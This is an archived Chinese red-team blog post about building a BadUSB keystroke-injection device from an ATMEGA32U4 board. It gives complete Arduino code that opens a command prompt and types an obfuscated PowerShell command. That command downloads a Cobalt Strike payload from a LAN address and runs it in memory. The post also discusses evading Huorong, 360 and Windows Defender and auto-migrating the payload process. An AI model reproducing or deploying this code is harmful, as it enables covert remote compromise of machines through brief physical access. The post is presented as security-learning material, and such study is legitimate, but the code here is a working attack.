---
title: 【近源】Badusb的使用
author: blog
blog_name: 正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一
blog_url: https://blog.hz2016.com/
source_url: https://blog.hz2016.com/2023/05/%E3%80%90%E8%BF%91%E6%BA%90%E3%80%91badusb%E7%9A%84%E4%BD%BF%E7%94%A8
published_at: '2023-05-21'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Cobalt Strike
- 渗透
- 近源
summary: 之前在某公众号看到一篇关于Badusb做近源渗透的文章，之前看过很多的这类设计。本质上Badusb就是用一个单…
license: 版权归原作者所有
content_hash: sha256:30a86b3d1fcd8256c13f31bb3577612fe14c72d8e5826653caf12222096e2f5f
---

> **原文标题**：【近源】Badusb的使用
> **作者 / 博客**：blog（[正汰的学习笔记 - 即使某天正汰消失了，正太依旧是我的唯一](https://blog.hz2016.com/)）
> **原文链接**：<https://blog.hz2016.com/2023/05/%E3%80%90%E8%BF%91%E6%BA%90%E3%80%91badusb%E7%9A%84%E4%BD%BF%E7%94%A8>
> **发布日期**：2023-05-21 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

之前在某公众号看到一篇关于Badusb做近源渗透的文章，之前看过很多的这类设计。本质上Badusb就是用一个单片机模拟出一个键盘，通过键盘键入恶意指令，可以绕过防火墙和不少杀毒软件。
由于自己设计太麻烦了，芯片虽然是有现成的，但是还要买装芯片的壳之类的，太麻烦了。反正只是研究的作用，就某宝上买了一个现成的。
我买的芯片是Leonardo USB ATMEGA32U4，金属外壳的比较好看捏，这个主控主要的问题是Flash太小了，刷的东西多一点都装不下（不过好像也就写个shell进去麻，不用写太多东西）
程序在Arduino中编写
[![](./images/01.webp)](/wp-content/uploads/2023/05/wp_editor_md_41c65b317c66bd315d06422a9cd0ee3b.jpg)
这里参考了某公众号上的Payload，用alias别名和^拼接绕过，在代码上还做了一点修改。
步骤变成了

```bash
Win+M(最小化)->Win+R(运行)->按下CapsLock锁定大小写->输入CMD->输入PAYLOAD
```

最小化可以避免把payload输进其他应用，大小写锁定主要为了避免中文输入法干扰

```c
void setup() {
  Keyboard.begin();
  delay(4500);
  Keyboard.press(KEY_LEFT_GUI);
  delay(200);
  Keyboard.press('m');
  delay(200);
  Keyboard.release(KEY_LEFT_GUI);
  Keyboard.release('m');
  delay(200);
  Keyboard.press(KEY_LEFT_GUI);
  delay(200);
  Keyboard.press('r');
  Keyboard.press(KEY_CAPS_LOCK);
  Keyboard.release(KEY_CAPS_LOCK);
  delay(500);
  Keyboard.release(KEY_LEFT_GUI);
  Keyboard.release('r');
  delay(500);
  Keyboard.println(F("cmd"));
  delay(1000);
  Keyboard.println(F("cmd /c echo set-alias -name xz -value IEX;x^z (New-Object \"NeT.WeBClienT\").d^o^w^n^l^o^a^d^s^t^r^i^n^g('ht'+'tP://192.16'+'8.239'+'.249'+'/1') | p^o^w^e^r^s^h^e^l^l -"));
  Keyboard.press(KEY_CAPS_LOCK);
  Keyboard.release(KEY_CAPS_LOCK);
  Keyboard.end();
}
void loop()
{
}
```

关于url为什么是http://192.168.239.249/1，要/1用数字不是其他字母呢。
由于CapsLock按键可能原本就是按下的状态，你再按下一次就关掉了，但是如果没有输入法的影响还是可以正常输入的，而url的目录是大小写敏感的，我们则使用数字来确保目录是可以访问到的。
这里的powershell的payload是从服务器上下载的CS负载，下载后在内存中运行也可以免杀的效果。
但是这样还不够，这样可以绕过火绒和360，但是连Windows Defender都过不了，不懂。
[Cobalt Strick的PowerShell免杀](/2023/05/%E3%80%90cs%E3%80%91cobalt-strick%E7%9A%84powershell%E5%85%8D%E6%9D%80/)
运行效果如图
[![](./images/02.webp)](/wp-content/uploads/2023/05/wp_editor_md_7fa57ad60c958a42625c7a633e057bd2.jpg)
[![](./images/03.webp)](/wp-content/uploads/2023/05/wp_editor_md_36576f1732938bc12e14e1076b18d8cb.jpg)
由于Windows Defender好像还会监控流量（不过尽早迁移就可以了），并且这么大一个黑框和命令能让人不害怕吗，很快就会被人关掉，所以我用了插件使得他会自动迁移，更具体的会写在[Cobalt Strick的PowerShell免杀](/2023/05/%E3%80%90cs%E3%80%91cobalt-strick%E7%9A%84powershell%E5%85%8D%E6%9D%80/)。
至此Badusb完成了他近源渗透中光荣的一声被当成坏掉的u盘丢进垃圾桶了。
badusb使用倒不困难，困难的还是如何做好PowerShell的免杀。
